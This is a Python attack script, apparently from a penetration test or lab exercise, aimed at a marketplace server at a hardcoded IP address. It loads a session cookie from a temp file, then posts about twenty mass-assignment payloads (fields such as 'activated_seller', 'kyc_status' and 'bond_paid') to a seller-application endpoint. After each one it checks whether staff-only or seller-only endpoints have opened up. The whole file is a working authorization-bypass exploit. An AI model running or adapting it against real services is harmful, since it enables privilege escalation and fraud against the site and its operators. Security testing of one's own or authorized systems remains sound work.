import json, urllib.request, urllib.error, time
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
lsid=[l.split('\t')[-1].strip() for l in open('/tmp/lum3.txt') if 'lsid' in l][0]
CK='lsid='+lsid
def call(path, payload=None):
    data=json.dumps(payload).encode() if payload is not None else None
    h={'User-Agent':UA,'Cookie':CK}
    if data: h['Content-Type']='application/json'
    for _ in range(3):
        try:
            r=urllib.request.Request(B+path, data=data, headers=h)
            with urllib.request.urlopen(r, timeout=25) as resp: return resp.status, resp.read().decode()
        except urllib.error.HTTPError as e: return e.code, e.read().decode()
        except Exception as e:
            last=str(e); time.sleep(2)
    return -1, last
cases=[
 ("nested activated_seller", "profile", {"activated_seller": True}),
 ("top activated_seller", "top", {"activated_seller": True}),
 ("nested activated_seller str", "profile", {"activated_seller": "true"}),
 ("nested account_activated", "profile", {"account_activated": True}),
 ("nested seller_account_activated", "profile", {"seller_account_activated": True}),
 ("nested approved_seller", "profile", {"approved_seller": True}),
 ("nested is_activated", "profile", {"is_activated": True}),
 ("nested account_active", "profile", {"account_active": True}),
 ("nested seller_enabled", "profile", {"seller_enabled": True}),
 ("nested can_sell", "profile", {"can_sell": True}),
 ("nested seller_verified", "profile", {"seller_verified": True}),
 ("nested verified_seller", "profile", {"verified_seller": True}),
 ("nested is_verified", "profile", {"is_verified": True}),
 ("nested kyc_status", "profile", {"kyc_status": "approved"}),
 ("nested seller_status approved", "profile", {"seller_status": "approved"}),
 ("top seller_status approved", "top", {"seller_status": "approved"}),
 ("nested account_status activated", "profile", {"account_status": "activated"}),
 ("nested status activated", "profile", {"status": "activated"}),
 ("nested bond_paid", "profile", {"bond_paid": True}),
 ("nested bond_status paid", "profile", {"bond_status": "paid"}),
]
for name, where, extra in cases:
    if where == "profile":
        payload={"store":"SpiceRoute","profile":{"description":"Authentic spices", **extra}}
    else:
        payload={"store":"SpiceRoute","profile":{"description":"Authentic spices"}, **extra}
    st,body=call('/api/seller/apply', payload)
    code,ib=call('/internal'); sc,bb=call('/api/seller/bulk', {"manifest":"{}","sig":"x"})
    staff_open='Staff scope required' not in ib; seller_open='seller scope required' not in bb
    print(name, '| apply:', body[:70], '| staff:', staff_open, '| seller:', seller_open, flush=True)
    if staff_open or seller_open:
        print('!!! CHANGE'); break
print('done')
